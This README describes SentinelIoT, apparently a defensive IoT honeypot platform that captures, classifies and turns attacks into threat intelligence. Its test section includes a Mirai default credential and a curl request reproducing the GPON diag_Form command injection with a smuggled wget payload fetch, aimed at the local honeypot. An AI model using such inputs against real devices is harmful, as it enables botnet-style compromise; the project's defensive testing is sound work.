# SentinelIoT — Honeypot-to-Threat-Intel SOC Platform

> Deploy deceptive IoT devices, capture what attackers really do, classify it with ML, and turn it into
> **actionable intelligence** — attacker profiles, botnet campaigns, ATT&CK mapping and firewall / STIX feeds —
> then **contain attackers automatically**.

![Live overview](docs/img/overview.png)

## Why it matters
Millions of IoT cameras and routers are compromised by botnets such as Mirai, Mozi and Gafgyt within minutes of being
exposed. Defenders rarely see the attacker's tooling. SentinelIoT closes the loop from *"someone touched my fake camera"*
to *"here is the botnet campaign, its payload host, and a blocklist your firewall can load right now."*

## What it does
| Stage | Capability |
|---|---|
| **Deceive** | Telnet (BusyBox shell emulator), **real SSH** (asyncssh, captures usernames/passwords & exec commands), HTTP router UI (login form, exploit hints for GPON / Shellshock / path traversal), MQTT broker (parses CONNECT credentials, PUBLISH/SUBSCRIBE topics). Nothing is ever executed or downloaded. |
| **Detect** | Behavioural windowing across sensors (a scan that touches several ports is recognised as a scan), Cowrie-style login policy that lets attackers "in" so their commands are recorded. |
| **Classify** | Pure-Python **Gaussian Naive Bayes vs nearest-centroid**, chosen by 5-fold CV; per-class probabilities, confusion matrix, F1 and a **novelty / anomaly score**. JSON model (no pickle). |
| **Score** | Transparent multi-factor risk engine (0-100) with a full breakdown. |
| **Enrich** | IOC extraction (URLs, hashes, CVEs, botnet families), MITRE ATT&CK mapping, optional Gemini/OpenAI narrative with deterministic fallback. |
| **Intelligence** | Attacker profiles + kill-chain stage, **campaign clustering** (shared payload host / command signature / credentials), credential statistics, ATT&CK coverage matrix. |
| **Respond** | **Auto-containment** of public IPs above a risk threshold, blocklist **enforced at the honeypot sockets**, analyst triage workflow. |
| **Share** | Firewall blocklist (`.txt`), IOC list (`.csv`), **STIX 2.1** bundle, Markdown / JSON / CSV incident reports. |

![Threat intel feed](docs/img/intel.png)

## Quick start
```bash
python run.py                 # installs deps if needed, then serves http://127.0.0.1:8000
# or
docker compose up --build
```
Open `http://127.0.0.1:8000`, then press **▶ Run Attack Simulation** on the Live Overview and watch events stream in,
attackers get auto-contained, and campaigns appear under **Threat Intel Feed**. API docs: `/docs`.

A fresh database is seeded with clearly labelled `DEMO` history (set `SEED_DEMO_DATA=false` to disable).
Demo data uses RFC 5737 documentation IPs only; tick/untick *include DEMO data* on the intel page, or call
`POST /api/demo/reset?confirm=true` to wipe it.

### Hit the real sensors
```bash
telnet 127.0.0.1 2323        # try root / xc3511, then: uname -a ; /bin/busybox MIRAI
ssh -p 2222 root@127.0.0.1   # any password after a couple of tries
curl "http://127.0.0.1:8088/GponForm/diag_Form?images/" -d "cmd=wget http://203.0.113.9/x"
python scripts/generate_demo_logs.py --count 8 --probe-sockets
```

## Configuration (`backend/.env`, see `.env.example`)
`IOT_SEC_API_KEY` (protect write endpoints) · `AUTO_BLOCK_THRESHOLD` / `AUTO_BLOCK_HOURS` ·
`HONEYPOT_HOST` + ports · `HONEYPOT_ENFORCE_BLOCKLIST` · `SEED_DEMO_DATA` · `CORS_ORIGINS` ·
`GEMINI_API_KEY` / `OPENAI_API_KEY` (optional).

## Tests
```bash
python -m unittest discover -s backend/tests -v      # 19 tests incl. real Telnet & SSH sessions
```

## Documentation
[Architecture](docs/ARCHITECTURE.md) · [ML engine](docs/ML.md) · [3-minute demo script](docs/DEMO_SCRIPT.md)

## Honest limitations
* Training data is **synthetic** (documented generator with overlapping classes and label noise); metrics are indicative,
  not production benchmarks. The next step is retraining on real captured sessions (the `events` table already stores them).
* The SSH sensor emulates a shell but not a full filesystem; Telnet/SSH shells are canned responses by design (safety).
* Binding to ports < 1024 (22/23/80) needs privileges or a port redirect; defaults use high ports on localhost.
* Run exposed sensors in an isolated network segment and set `IOT_SEC_API_KEY` before exposing the API.

## Contributors
- **Harsh Trivedi** – Project Lead & Developer
